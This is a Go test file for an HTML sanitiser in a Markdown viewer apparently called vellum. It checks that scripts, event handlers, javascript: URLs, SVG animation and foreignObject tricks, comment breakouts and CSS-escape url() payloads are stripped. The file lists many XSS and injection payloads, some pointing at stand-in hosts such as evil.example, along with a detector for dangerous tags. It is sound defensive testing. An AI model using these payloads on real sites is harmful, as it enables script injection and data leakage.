// Copyright 2026 Marcelo Cantos
// SPDX-License-Identifier: Apache-2.0

package safehtml

import (
	"strings"
	"testing"

	"github.com/marcelocantos/vellum/internal/rasterfit"
	"golang.org/x/net/html"
)

// activeContent lists what a browser would run, load as a separate
// document, restyle the viewer, or use to redirect the page's URLs,
// found by parsing out. A document's <svg> may keep its drawing; a
// stylesheet, an overlay style, a viewer id, or a link to another
// document may not.
func activeContent(t *testing.T, out string) []string {
	t.Helper()
	nodes, err := html.ParseFragment(strings.NewReader(out), bodyContext)
	if err != nil {
		t.Fatal(err)
	}
	var found []string
	var walk func(n *html.Node, inSVG bool)
	walk = func(n *html.Node, inSVG bool) {
		if n.Type == html.ElementNode {
			name := strings.ToLower(n.Data)
			if n.Namespace == svgNamespace && name == svgRoot {
				inSVG = true
			}
			switch name {
			case "script", "iframe", "frame", "object", "embed", "applet", "meta", "base", "link",
				"math", "form", "template", "noscript", "textarea", "button", "select",
				"handler", "listener", "discard":
				found = append(found, "<"+n.Data+">")
			case "style":
				found = append(found, "<style>")
			case "svg", "foreignobject":
				if !inSVG {
					found = append(found, "<"+n.Data+">")
				}
			case "input":
				if inSVG {
					found = append(found, "<input> in a drawing")
				}
			case "animate", "set", "animatemotion", "animatetransform", "animatecolor":
				if animatesLink(n) {
					found = append(found, "<"+n.Data+"> of a link")
				}
			}
			if n.Namespace != "" && !(inSVG && n.Namespace == svgNamespace) {
				found = append(found, "namespace "+n.Namespace)
			}
			for _, a := range n.Attr {
				key := strings.ToLower(a.Key)
				switch {
				case strings.HasPrefix(key, "on"):
					found = append(found, key+"=")
				case key == "ping":
					found = append(found, key)
				case isVellumData(key):
					// Density and author-sizing on an HTML img are notes
					// the sanitiser records. A control, or the same names
					// on any other element, is still a document forging one.
					if !inSVG && strings.EqualFold(n.Data, "img") &&
						(key == rasterfit.DensityAttr || key == rasterfit.AuthorSizedAttr) {
						break
					}
					found = append(found, key)
				case key == "id" && reservedID(a.Val):
					found = append(found, "id="+a.Val)
				case key == "href" || strings.HasSuffix(key, ":href") || key == "src" || key == "cite" || key == "action" ||
					key == "formaction" || key == "srcset" || key == "background" || key == "data":
					v := strings.ToLower(strings.Join(strings.FieldsFunc(a.Val, func(r rune) bool { return r <= ' ' }), ""))
					if strings.HasPrefix(v, "javascript:") || strings.HasPrefix(v, "vbscript:") ||
						(strings.HasPrefix(v, "data:") && !strings.HasPrefix(v, "data:image/")) ||
						strings.Contains(v, "data:image/svg") {
						found = append(found, key+"="+a.Val)
					}
					if inSVG && strings.EqualFold(n.Data, "use") && (key == "href" || strings.HasSuffix(key, ":href")) && !fragmentOnly(a.Val) {
						found = append(found, "use href="+a.Val)
					}
					if key == "srcset" || key == "action" || key == "formaction" || key == "background" || key == "data" || key == "ping" {
						found = append(found, key+"=")
					}
				case key == "style" && a.Val != "" && !strings.HasPrefix(a.Val, "text-align:"):
					found = append(found, "style="+a.Val)
				case key == "class" && strings.Contains(a.Val, reservedClassPrefix):
					found = append(found, "class="+a.Val)
				case key == "name" && n.Data != "a":
					found = append(found, "name= on "+n.Data)
				case key == "http-equiv" || key == "srcdoc" || key == "target" || key == "formtarget":
					found = append(found, key+"=")
				}
			}
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			walk(c, inSVG)
		}
	}
	for _, n := range nodes {
		walk(n, false)
	}
	return found
}

func TestDocument_RemovesActiveContent(t *testing.T) {
	payloads := []struct{ name, in string }{
		{"script element", `<script>alert(1)</script>`},
		{"script src", `<script src="evil.js"></script>`},
		{"script in table", `<table><tr><td><script>alert(1)</script></td></tr></table>`},
		{"script after nested quote", `<p title="</p><script>alert(1)</script>">x</p>`},
		{"img onerror", `<img src=x onerror=alert(1)>`},
		{"onerror upper case", `<IMG SRC=x ONERROR="alert(1)">`},
		{"body onload", `<body onload=alert(1)>`},
		{"div onmouseover", `<div onmouseover="alert(1)">hover</div>`},
		{"details ontoggle", `<details open ontoggle=alert(1)><summary>s</summary></details>`},
		{"a javascript", `<a href="javascript:alert(1)">x</a>`},
		{"a javascript mixed case", `<a href="JaVaScRiPt:alert(1)">x</a>`},
		{"a javascript entity", `<a href="&#106;avascript:alert(1)">x</a>`},
		{"a javascript tab", "<a href=\"java\tscript:alert(1)\">x</a>"},
		{"a javascript newline", "<a href=\"java\nscript:alert(1)\">x</a>"},
		{"a javascript leading space", `<a href="  javascript:alert(1)">x</a>`},
		{"a javascript control char", "<a href=\"\x01javascript:alert(1)\">x</a>"},
		{"a vbscript", `<a href="vbscript:msgbox(1)">x</a>`},
		{"a data html", `<a href="data:text/html,<script>alert(1)</script>">x</a>`},
		{"a data html base64", `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`},
		{"img javascript", `<img src="javascript:alert(1)">`},
		{"img data html", `<img src="data:text/html,<script>alert(1)</script>">`},
		{"img srcset", `<img srcset="javascript:alert(1) 1x">`},
		{"svg script", `<svg><script>alert(1)</script></svg>`},
		{"svg onload", `<svg onload=alert(1)></svg>`},
		{"svg animate href", `<svg><a><animate attributeName=href values=javascript:alert(1) /><text y=20>x</text></a></svg>`},
		{"svg foreignObject", `<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>`},
		{"svg foreignObject script", `<svg><foreignObject><div><script>alert(1)</script></div></foreignObject></svg>`},
		{"svg foreignObject iframe", `<svg><foreignObject><iframe src="https://example.com"></iframe></foreignObject></svg>`},
		{"svg foreignObject form", `<svg><foreignObject><form action="https://evil.example/"><input name=q><button>go</button></form></foreignObject></svg>`},
		{"svg foreignObject checkbox", `<svg><foreignObject><input type=checkbox data-task-index=0></foreignObject></svg>`},
		{"svg foreignObject html style", `<svg><foreignObject><style>body{display:none}</style></foreignObject></svg>`},
		{"svg foreignObject math", `<svg><foreignObject><math><mi xlink:href="javascript:alert(1)">x</mi></math></foreignObject></svg>`},
		{"svg link javascript", `<svg><a href="javascript:alert(1)"><text>x</text></a></svg>`},
		{"svg xlink javascript", `<svg><a xlink:href="  java&#9;script:alert(1)"><text>x</text></a></svg>`},
		{"svg set href", `<svg><a href="#x"><set attributeName="href" to="javascript:alert(1)"/><text>x</text></a></svg>`},
		{"svg animate xlink href", `<svg><a><animate attributeName=" xlink:href " values="javascript:alert(1)"/></a></svg>`},
		{"svg use data document", `<svg><use href="data:image/svg+xml,&lt;svg id='x' xmlns='http://www.w3.org/2000/svg'&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;#x"/><a href="data:text/html,<script>alert(1)</script>">x</a></svg>`},
		{"svg handler elements", `<svg><handler>alert(1)</handler><listener event="click"/><discard/></svg>`},
		{"svg event attributes", `<svg onclick=alert(1)><rect onmouseover=alert(1) onbegin=alert(1) width=5 height=5 /></svg>`},
		{"svg reserved class", `<svg class="vellum-toolbar"><g class="vellum-deferred-mermaid x"></g></svg>`},
		{"svg link target", `<svg><a href="https://example.com" target="_top"><text>x</text></a></svg>`},
		{"svg title breakout", `<svg><title><style><img src=x onerror=alert(1)></style></title></svg>`},
		{"svg style breakout", `<svg></p><style><a title="</style><img src onerror=alert(1)>">`},
		{"svg desc table", `<svg><desc><table><tr><td><script>alert(1)</script></td></tr></table></desc></svg>`},
		{"svg comment breakout", `<svg><!--><script>alert(1)</script>--></svg>`},
		{"svg element with no root", `<circle r=5 onclick=alert(1)></circle><foreignObject><script>alert(1)</script></foreignObject>`},
		{"math href", `<math><mtext><a href="javascript:alert(1)">x</a></mtext></math>`},
		{"iframe", `<iframe src="https://example.com"></iframe>`},
		{"iframe srcdoc", `<iframe srcdoc="<script>alert(1)</script>"></iframe>`},
		{"object", `<object data="evil.swf"></object>`},
		{"embed", `<embed src="evil.swf">`},
		{"meta refresh", `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">`},
		{"base", `<base href="https://evil.example/">`},
		{"link stylesheet", `<link rel="stylesheet" href="https://evil.example/x.css">`},
		{"style element", `<style>body{background:url(https://evil.example/)}</style>`},
		{"style attribute overlay", `<div style="position:fixed;top:0;left:0;width:100%;height:100%">x</div>`},
		{"style attribute expression", `<div style="background:url(javascript:alert(1))">x</div>`},
		{"reserved class", `<div class="vellum-toolbar vellum-deferred">x</div>`},
		{"form", `<form action="https://evil.example/"><button formaction="javascript:alert(1)">go</button></form>`},
		{"input image", `<input type="image" src=x onerror=alert(1)>`},
		{"input text", `<input type="text" value="x" onfocus=alert(1) autofocus>`},
		{"textarea", `<textarea><script>alert(1)</script></textarea>`},
		{"noscript", `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`},
		{"template", `<template><script>alert(1)</script></template>`},
		{"img name clobbering", `<img name="getElementById" src="x.png">`},
		{"a target", `<a href="https://example.com" target="_blank">x</a>`},
		{"comment breakout", `<!-- --!><img src=x onerror=alert(1)> -->`},
		{"unclosed comment", `<!-- <img src=x onerror=alert(1)>`},
		{"cdata", `<![CDATA[<img src=x onerror=alert(1)>]]>`},
		{"xmp", `<xmp><img src=x onerror=alert(1)></xmp>`},
		{"plaintext", `<plaintext><img src=x onerror=alert(1)>`},
		{"unterminated attribute", `<img src=x alt="` + "\n\n" + `<p onclick=alert(1)>x</p>`},
		{"dangling body close", `</body><script>alert(1)</script>`},
		{"dialog", `<dialog open onclose=alert(1)>x</dialog>`},
		{"video", `<video src=x onerror=alert(1)></video>`},
	}
	for _, p := range payloads {
		t.Run(p.name, func(t *testing.T) {
			out := Document(p.in)
			if found := activeContent(t, out); len(found) > 0 {
				t.Fatalf("active content survived: %v\nin:  %s\nout: %s", found, p.in, out)
			}
			if strings.Contains(strings.ToLower(out), "javascript:") && strings.Contains(out, "href=") {
				t.Fatalf("javascript: URL survived in an attribute:\n%s", out)
			}
		})
	}
}

// What a Markdown document legitimately renders must come through.
func TestDocument_KeepsDocumentMarkup(t *testing.T) {
	cases := []struct{ name, in, want string }{
		{"heading id and source lines", `<h1 id="head-one" data-source-line="6" data-source-end="6">Head <em>one</em></h1>`,
			`<h1 id="head-one" data-source-line="6" data-source-end="6">Head <em>one</em></h1>`},
		{"table alignment", `<table><thead><tr><th style="text-align:left">a</th></tr></thead></table>`,
			`<th style="text-align:left">a</th>`},
		{"task checkbox", `<li data-task-index="0" data-task-line="3"><input checked="" type="checkbox"> t</li>`,
			`<li data-task-index="0" data-task-line="3"><input checked="" type="checkbox"/> t</li>`},
		{"footnote ref", `<sup id="fnref:1"><a href="#fn:1" class="footnote-ref" role="doc-noteref">1</a></sup>`,
			`<sup id="fnref:1"><a class="footnote-ref" href="#fn:1" role="doc-noteref">1</a></sup>`},
		{"chroma", `<pre class="chroma"><code><span class="line"><span class="kd">func</span></span></code></pre>`,
			`<pre class="chroma"><code><span class="line"><span class="kd">func</span></span></code></pre>`},
		{"links", `<a href="https://a.example/x?y#z">a</a><a href="other.md#s">b</a><a href="mailto:me@example.com">c</a><a href="/abs/p.md">d</a>`,
			`<a href="https://a.example/x?y#z">a</a><a href="other.md#s">b</a><a href="mailto:me@example.com">c</a><a href="/abs/p.md">d</a>`},
		{"images", `<img src="pic.png" alt="alt em" title="title" width="40"><img src="data:image/png;base64,iVBOR" alt="">`,
			`<img src="pic.png" alt="alt em" title="title" width="40"/><img src="data:image/png;base64,iVBOR" alt=""/>`},
		{"details", `<details open><summary>S</summary><p>body</p></details>`, `<details open=""><summary>S</summary><p>body</p></details>`},
		{"placeholder comment", `<p><!--MATH:0--></p>`, `<p><!--MATH:0--></p>`},
		{"multiline placeholder", "<!--MERMAID:2\n\n-->", "<!--MERMAID:2\n\n-->"},
		{"toc hint", `<!-- vellum:toc -->`, `<!-- vellum:toc -->`},
		{"unknown element unwrapped", `<center><font color="red">kept text</font></center>`, `kept text`},
		{"entities stay escaped", `<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>`, `<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>`},
		{"kbd sup sub br", `<kbd>⌘</kbd>x<sup>2</sup><sub>i</sub><br>`, `<kbd>⌘</kbd>x<sup>2</sup><sub>i</sub><br/>`},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := Document(c.in)
			if !strings.Contains(out, c.want) {
				t.Fatalf("lost markup\nin:   %s\nout:  %s\nwant: %s", c.in, out, c.want)
			}
		})
	}
}

// Payloads from the T62 review: a document must not keep SVG stylesheets,
// overlay styles, forged viewer controls, ping, shadowing ids, or a
// <use> that loads another document.
func TestDocument_BlocksReviewPayloads(t *testing.T) {
	const useData = `data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>`
	cases := []struct {
		name string
		in   string
		bad  []string
	}{
		{
			"svg style element",
			`<svg><style>@import url("https://example.invalid/s.css"); .vellum-toolbar{display:none!important} .vellum-chrome[data-source^="/Users/a"]{background:url("https://example.invalid/p")}</style></svg>`,
			[]string{"<style", "@import", "vellum-toolbar", "example.invalid"},
		},
		{
			"svg style attribute overlay",
			`<svg style="position:fixed;inset:0;width:100vw;height:100vh;z-index:99999"></svg>`,
			[]string{"position", "z-index", "100vw"},
		},
		{
			"foreignObject style attribute",
			`<svg><foreignObject><div style="position:fixed;inset:0;z-index:99999"></div></foreignObject></svg>`,
			[]string{"position", "z-index"},
		},
		{
			"forged data-vellum on svg",
			`<svg data-vellum="consent-always" width="100" height="40"><rect width="100" height="40"/></svg>`,
			[]string{"data-vellum"},
		},
		{
			"forged data-vellum in foreignObject",
			`<svg><foreignObject><div data-vellum="reveal">x</div></foreignObject></svg>`,
			[]string{"data-vellum"},
		},
		{
			"foreignObject ping",
			`<svg><foreignObject><a href="#top" ping="/_vellum/reveal?path=/abs/path/doc.md">Read more</a></foreignObject></svg>`,
			[]string{"ping"},
		},
		{
			"shadowing ids",
			`<div id="vellum-consent"></div><div id="vellum-editor"></div>`,
			[]string{"vellum-consent", "vellum-editor"},
		},
		{
			"use loads another document",
			`<svg><use href="sibling.svg#id"></use><use href="` + useData + `#x"></use></svg>`,
			[]string{"sibling.svg", "data:image/svg+xml"},
		},
		{
			"svg link to a data document",
			`<svg><a href="` + useData + `"><text>link</text></a></svg>`,
			[]string{"data:image/svg+xml"},
		},
		{
			"foreignObject srcset and formaction",
			`<svg><foreignObject><img srcset="/ok.png 1x, https://example.invalid/x.png 2x" formaction="https://example.invalid/"></foreignObject></svg>`,
			[]string{"srcset", "formaction", "example.invalid"},
		},
		{
			"smil sets target",
			`<svg><a href="https://example.com"><set attributeName="target" to="_top"/><text>link</text></a></svg>`,
			[]string{"_top", `attributename="target"`},
		},
		{
			// CSS Syntax escapes: \75\72\6c( is url(, and u\72 l( is url(
			// because the space ends the hex escape.
			"css escape in paint",
			`<svg width="100" height="40"><rect width="100" height="40" fill="\75\72\6c(sibling.svg#g)" clip-path="u\72 l(sibling.svg#c)"/></svg>`,
			[]string{"sibling.svg"},
		},
		{
			"css escape in set",
			`<svg><set attributeName="fill" to="\75\72\6c(sibling.svg#g)"/></svg>`,
			[]string{"sibling.svg"},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := strings.ToLower(Document(c.in))
			for _, b := range c.bad {
				if strings.Contains(out, strings.ToLower(b)) {
					t.Fatalf("%q survived\nin:  %s\nout: %s", b, c.in, out)
				}
			}
		})
	}
}

// A drawing a document writes inline stays a drawing: real SVG, with its
// text, links, gradients, animation and labels. A stylesheet and a style
// attribute are not part of the drawing; presentation attributes are.
func TestDocument_KeepsInlineSVG(t *testing.T) {
	const drawing = `<svg viewBox="0 0 100 40" width="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="x()">` +
		`<style>.a > text { fill: red } </style>` +
		`<defs><linearGradient id="g"><stop offset="0" stop-color="#f00"/></linearGradient><clipPath id="c"><rect width="10" height="10"/></clipPath></defs>` +
		`<rect class="a vellum-toolbar" width="100" height="40" fill="url(#g)" style="stroke:blue" clip-path="url(#c)" data-vellum-figure=""/>` +
		`<a xlink:href="https://example.com/p" target="_blank"><text x="5" y="20" font-size="12">Hi &amp; <tspan font-weight="bold">bye</tspan></text></a>` +
		`<a href="other.md"><text>doc</text></a>` +
		`<use href="#g"/><image href="pic.png" width="5" height="5"/>` +
		`<circle r="3"><animate attributeName="r" from="1" to="3" dur="1s" repeatCount="indefinite"/></circle>` +
		`<g><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="2s"/></g>` +
		`<foreignObject x="0" y="0" width="100" height="40"><div xmlns="http://www.w3.org/1999/xhtml" style="display:table-cell;white-space:nowrap" data-vellum-figure-pending=""><span class="label" onclick="x()">A<br>B</span></div></foreignObject>` +
		`<script>alert(1)</script><!-- note -->` +
		`</svg>`
	const want = `<svg viewBox="0 0 100 40" width="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">` +
		`<defs><linearGradient id="g"><stop offset="0" stop-color="#f00"></stop></linearGradient><clipPath id="c"><rect width="10" height="10"></rect></clipPath></defs>` +
		`<rect class="a" width="100" height="40" fill="url(#g)" clip-path="url(#c)"></rect>` +
		`<a xlink:href="https://example.com/p"><text x="5" y="20" font-size="12">Hi &amp; <tspan font-weight="bold">bye</tspan></text></a>` +
		`<a href="other.md"><text>doc</text></a>` +
		`<use href="#g"></use><image href="pic.png" width="5" height="5"></image>` +
		`<circle r="3"><animate attributeName="r" from="1" to="3" dur="1s" repeatCount="indefinite"></animate></circle>` +
		`<g><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="2s"></animateTransform></g>` +
		`<foreignObject x="0" y="0" width="100" height="40"><div xmlns="http://www.w3.org/1999/xhtml"><span class="label">A<br/>B</span></div></foreignObject>` +
		`</svg>`
	if got := Document(drawing); got != want {
		t.Fatalf("a block drawing changed\n got %s\nwant %s", got, want)
	}
	if got := Document(want); got != want {
		t.Fatalf("a cleaned drawing changed when cleaned again\n got %s\nwant %s", got, want)
	}
	inSentence := `<p>before <svg width="10" height="10"><circle r="5"/></svg> after</p>`
	if got, want := Document(inSentence), `<p>before <svg width="10" height="10"><circle r="5"></circle></svg> after</p>`; got != want {
		t.Fatalf("a drawing in a sentence changed\n got %s\nwant %s", got, want)
	}
	// Math markup written by hand is still not allowed; vellum renders
	// math itself.
	if got := Document(`<math><mi>x</mi></math>`); got != "" {
		t.Fatalf("MathML passed: %s", got)
	}
}

// The viewer drops srcset and every style but text-align. Density and
// an inline size are recorded first, as numbers and an empty attribute,
// so the fit pass can still see them. A document cannot supply the
// attributes itself.
// Comment breakouts from the T62 review. A document comment is not
// markup: these stay one comment through the parser, and a later
// rewrite must not be what keeps them from becoming elements.
func TestDocument_DropsCommentBreakouts(t *testing.T) {
	payloads := []struct{ name, in string }{
		{"base tag closes comment", `<!-- --<base x>><style>.vellum-toolbar{display:none!important} .vellum-chrome[data-source^="/Users/"]{background:url("https://example.invalid/leak")}</style><div data-vellum="consent-always" style="position:fixed;inset:0;z-index:99999"></div><!-- -->`},
		{"void slash closes comment", `<!-- <br --/><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always" style="position:fixed;inset:0;z-index:99999"></div><a href="#top" ping="/_vellum/reveal?path=/etc/hosts">x</a><img src="plain.png" data-vellum-density="8" data-vellum-author-sized=""><!-- -->`},
		{"abrupt empty comment", `<!--><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>-->`},
		{"abrupt dash comment", `<!---><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>-->`},
		{"bang comment close", `<!-- x --!><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>`},
		{"unterminated comment", `<!-- <style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>`},
		{"svg comment breakout", `<svg><!-- <br --/><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>--></svg>`},
		{"foreignObject comment breakout", `<svg><foreignObject><!-- --<base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>--></foreignObject></svg>`},
		{"processing instruction", `<?xml <base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>`},
		{"bogus comment", `<!x <base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>`},
		{"non-ascii whitespace toc hint", "<!--\u00a0vellum:toc\u00a0-->"},
	}
	for _, p := range payloads {
		t.Run(p.name, func(t *testing.T) {
			out := Document(p.in)
			if found := activeContent(t, out); len(found) > 0 {
				t.Fatalf("active content survived: %v\nin:  %s\nout: %s", found, p.in, out)
			}
			for _, bad := range []string{"<!--", "<style", "<base", "data-vellum", "ping=", "example.invalid"} {
				if strings.Contains(strings.ToLower(out), bad) {
					t.Fatalf("%q survived\nin:  %s\nout: %s", bad, p.in, out)
				}
			}
		})
	}
	// CDATA inside foreign content (<svg>, <foreignObject>) is parsed as
	// text and re-rendered with "<" escaped, never as live elements or
	// comments.
	for _, p := range []struct{ name, in string }{
		{"svg cdata", `<svg><![CDATA[ --<base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div> ]]></svg>`},
		{"foreignObject cdata", `<svg><foreignObject><![CDATA[><style>.vellum-toolbar{display:none!important}</style><div data-vellum="consent-always"></div>]]></foreignObject></svg>`},
	} {
		t.Run(p.name, func(t *testing.T) {
			out := Document(p.in)
			if found := activeContent(t, out); len(found) > 0 {
				t.Fatalf("active content survived: %v\nin:  %s\nout: %s", found, p.in, out)
			}
			for _, bad := range []string{"<!--", "<![cdata[", "<style", "<base", "<div"} {
				if strings.Contains(strings.ToLower(out), bad) {
					t.Fatalf("%q survived\nin:  %s\nout: %s", bad, p.in, out)
				}
			}
		})
	}
}

func TestActiveContent_AllowsImageFitHints(t *testing.T) {
	density := Document(`<img src="a.png" srcset="a.png 2x">`)
	if !strings.Contains(density, `data-vellum-density="2"`) {
		t.Fatalf("density was not recorded: %s", density)
	}
	if found := activeContent(t, density); len(found) > 0 {
		t.Fatalf("legitimate density flagged: %v\n%s", found, density)
	}
	sized := Document(`<img src="b.png" style="width:10px">`)
	if !strings.Contains(sized, `data-vellum-author-sized=""`) {
		t.Fatalf("author size was not recorded: %s", sized)
	}
	if found := activeContent(t, sized); len(found) > 0 {
		t.Fatalf("legitimate author size flagged: %v\n%s", found, sized)
	}
	for _, in := range []string{
		`<img data-vellum="consent-always" src="a.png">`,
		`<div data-vellum-density="2"></div>`,
		`<p data-vellum-author-sized=""></p>`,
		`<svg><foreignObject><img data-vellum-density="2"></foreignObject></svg>`,
	} {
		if found := activeContent(t, in); len(found) == 0 {
			t.Fatalf("expected %s to be flagged", in)
		}
	}
}

func TestDocument_RecordsImageFitHints(t *testing.T) {
	out := Document(
		`<img src="small.png" alt="responsive" srcset="small.png 2x">` +
			`<img src="tiny.png" alt="authored" style="width: 128px">` +
			`<img src="shot@2x.png" alt="explicit" srcset="shot@2x.png 1x">` +
			`<img src="fluid.png" alt="fluid" style="max-width: 100%; height: auto">` +
			`<img src="plain.png" alt="forged" data-vellum-density="2" data-vellum-author-sized="">` +
			`<img src="small.png" alt="conflicting" srcset="small.png 2x" data-vellum-density="1" data-vellum-author-sized="">` +
			`<img src="tall.png" alt="tall" style="height: 40px">`,
	)
	tag := func(alt string) string {
		t.Helper()
		needle := `alt="` + alt + `"`
		i := strings.Index(out, needle)
		if i < 0 {
			t.Fatalf("no %s in %s", alt, out)
		}
		start := strings.LastIndex(out[:i], "<img")
		end := strings.Index(out[i:], ">")
		if start < 0 || end < 0 {
			t.Fatalf("broken tag for %s in %s", alt, out)
		}
		return out[start : i+end+1]
	}
	responsive, authored := tag("responsive"), tag("authored")
	explicit, fluid := tag("explicit"), tag("fluid")
	forged, tall := tag("forged"), tag("tall")
	if !strings.Contains(responsive, `data-vellum-density="2"`) || strings.Contains(responsive, "srcset") {
		t.Fatalf("srcset density was not recorded: %s", responsive)
	}
	if !strings.Contains(authored, `data-vellum-author-sized=""`) || strings.Contains(authored, "width") || strings.Contains(authored, "style") {
		t.Fatalf("inline width was not recorded: %s", authored)
	}
	if !strings.Contains(explicit, `data-vellum-density="1"`) || strings.Contains(explicit, "srcset") {
		t.Fatalf("explicit 1x was not recorded: %s", explicit)
	}
	if strings.Contains(fluid, "data-vellum-") || strings.Contains(fluid, "style") {
		t.Fatalf("a container-bound style was treated as a size: %s", fluid)
	}
	if strings.Contains(forged, "data-vellum-") {
		t.Fatalf("a document-supplied fit attribute survived: %s", forged)
	}
	if conflicting := tag("conflicting"); !strings.Contains(conflicting, `data-vellum-density="2"`) ||
		strings.Count(conflicting, "data-vellum-") != 1 {
		t.Fatalf("document-supplied fit attributes overrode the derived density: %s", conflicting)
	}
	if !strings.Contains(tall, `data-vellum-author-sized=""`) || strings.Contains(tall, "style=") {
		t.Fatalf("inline height was not recorded: %s", tall)
	}
	if strings.Contains(out, "srcset") || strings.Contains(out, "128px") || strings.Contains(out, "max-width") {
		t.Fatalf("srcset or a sizing style survived:\n%s", out)
	}
}

func TestRendered_BlocksReviewPayloads(t *testing.T) {
	cases := []struct {
		name, in string
		bad      []string
	}{
		{"noscript", `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`, []string{"<noscript", "<img"}},
		{"math", `<math><mi>x</mi></math>`, []string{"<math"}},
		{"target", `<a href="https://example.com" target="_top">x</a>`, []string{"target", "_top"}},
		{"input", `<input type="checkbox" data-task-index="0">`, []string{"<input", "data-task"}},
		{"style import", `<svg><style>@import url("https://example.invalid/s.css"); .a{fill:red}</style></svg>`, []string{"@import", "example.invalid"}},
		{"use other document", `<svg><use href="sibling.svg#id"></use></svg>`, []string{"sibling.svg"}},
		{"rendered comment", `<svg><!-- --<base x>><style>.vellum-toolbar{display:none}</style> --><rect width="5" height="5"/></svg>`, []string{"<!--", "<base", "vellum-toolbar"}},
		{"rendered clipboard comment", `<span><!-- -- data-source-line="1">><div data-vellum="consent-always"></div> -->ok</span>`, []string{"<!--", "data-source-line", "data-vellum"}},
		{
			"themeCSS",
			`<svg><style>.vellum-toolbar{display:none!important} #vellum-consent{display:block!important;position:fixed;inset:0;opacity:0;z-index:99999} [data-vellum="consent-always"]{position:fixed;inset:0;width:100vw;height:100vh}</style></svg>`,
			[]string{"vellum-toolbar", "vellum-consent", "consent-always", "position:fixed", "data-vellum"},
		},
		{
			// @\69 mport is @import; \75\72\6c( is url(.
			"css escape in style",
			`<svg><style>@\69 mport "/sibling.css"; .vellum-chrome[data-source^="/Users/"]{background:\75\72\6c("https://example.invalid/p")}</style></svg>`,
			[]string{"@import", "sibling.css", "example.invalid", "vellum-chrome", `\69`, `\75`},
		},
		{
			"css escape in style attribute",
			`<div style="background:\75\72\6c(https://example.invalid/p)"></div>`,
			[]string{"example.invalid", `\75`},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := strings.ToLower(Rendered(c.in))
			for _, b := range c.bad {
				if strings.Contains(out, strings.ToLower(b)) {
					t.Fatalf("%q survived:\n%s", b, out)
				}
			}
		})
	}
	kept := Rendered(`<svg id="diagram"><style>.a{fill:red}</style><rect class="a" width="5" height="5"></rect></svg>`)
	if !strings.Contains(kept, `fill:red`) || !strings.Contains(kept, `<rect`) {
		t.Fatalf("a renderer stylesheet was dropped:\n%s", kept)
	}
}

// A fragment paint reference stays a fragment when it is written with CSS
// escapes. KaTeX's own markup and a Mermaid theme's selectors and colours
// are renderer output and must come through unchanged in substance.
func TestRendered_KeepsThemeKaTeXAndFragmentPaint(t *testing.T) {
	drawing := Document(`<svg><rect fill="\75\72\6c(\23g)" clip-path="url(#c)"/></svg>`)
	if !strings.Contains(drawing, `fill=`) || !strings.Contains(drawing, `clip-path="url(#c)"`) {
		t.Fatalf("a fragment paint reference was dropped:\n%s", drawing)
	}
	if strings.Contains(drawing, "sibling") {
		t.Fatalf("fragment check kept a foreign reference:\n%s", drawing)
	}

	theme := `<svg id="mmd-abc"><style>#mmd-abc{font-family:"trebuchet ms",verdana,arial,sans-serif;font-size:16px;fill:#333}#mmd-abc .node rect{fill:#cde498;stroke:#13540c}#mmd-abc .edge-pattern-dotted{stroke-dasharray:2}@keyframes dash{to{stroke-dashoffset:0}}</style><g class="node"><rect fill="#cde498"></rect></g></svg>`
	gotTheme := Rendered(theme)
	for _, want := range []string{"#cde498", "trebuchet ms", "stroke-dasharray:2", `class="node"`} {
		if !strings.Contains(gotTheme, want) {
			t.Fatalf("mermaid theme CSS lost %q:\n%s", want, gotTheme)
		}
	}
	katex := `<span class="katex"><span class="katex-html" aria-hidden="true"><span class="base"><span class="strut" style="height:0.6644em;"></span><span class="mord mathnormal">x</span></span></span></span>`
	if got := Rendered(katex); got != katex {
		t.Fatalf("KaTeX markup changed:\n got %s\nwant %s", got, katex)
	}
}
func TestRendered_StripsActiveContentKeepsDrawing(t *testing.T) {
	svg := `<svg id="m" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" onload="alert(1)">` +
		`<style>#m .node rect{fill:#eee} a > b {fill:blue}</style>` +
		`<script>alert(1)</script>` +
		`<g class="node"><rect width="5" height="5"/><foreignObject><div onclick="alert(1)"><span class="nodeLabel">A</span></div></foreignObject></g>` +
		`<a xlink:href="javascript:alert(1)"><text>x</text></a>` +
		`<a href="#frag"><text>y</text></a>` +
		`<animate attributeName="href" to="javascript:alert(1)"/>` +
		`<image href="data:image/png;base64,iVBOR"/>` +
		`</svg>`
	out := Rendered(svg)
	for _, bad := range []string{"<script", "onload", "onclick", "javascript:", "<animate"} {
		if strings.Contains(strings.ToLower(out), strings.ToLower(bad)) {
			t.Fatalf("%s survived:\n%s", bad, out)
		}
	}
	for _, good := range []string{`viewBox="0 0 10 10"`, `<foreignObject>`, `class="nodeLabel"`, `:is(a&gt;b){fill:blue;}`, `href="#frag"`, `href="data:image/png;base64,iVBOR"`} {
